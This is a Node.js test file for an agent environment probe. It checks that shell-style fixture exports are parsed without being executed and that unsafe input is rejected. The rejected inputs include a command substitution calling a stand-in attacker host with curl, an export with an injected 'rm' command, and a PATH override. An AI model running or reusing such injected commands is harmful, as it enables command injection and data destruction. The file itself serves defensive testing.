import assert from 'node:assert/strict';
import test from 'node:test';
import { applyFixtureExports, probeAgentEnvironment } from './agent_environment_probe.mjs';

test('fixture exports select credentials and roots without executing shell text',()=>{
  const before = {PATH:'/fixture/bin',CLAUDE_CONFIG_DIR:'/previous'};
  const after = applyFixtureExports(before,"export ANTHROPIC_API_KEY='sk-synthetic'\nunset CLAUDE_CONFIG_DIR\n");
  assert.equal(after.ANTHROPIC_API_KEY,'sk-synthetic');
  assert.equal(after.CLAUDE_CONFIG_DIR,undefined);
  assert.equal(before.CLAUDE_CONFIG_DIR,'/previous');
  assert.equal(after.PATH,before.PATH);
});

test('malformed, unsupported and executable fixture exports fail closed',()=>{
  for (const text of ["export PATH='/attacker'",'$(curl attacker)',"export ANTHROPIC_API_KEY='a'; rm fixture",
    'export ANTHROPIC_API_KEY=unquoted',"export ANTHROPIC_API_KEY='first'\ninvalid",'unset HOME']) {
    assert.throws(()=>applyFixtureExports({},text));
  }
});

test('real-provider probes require an explicit isolated executor',async()=>{
  await assert.rejects(probeAgentEnvironment({tool:'claude'}),/isolated executor/);
});
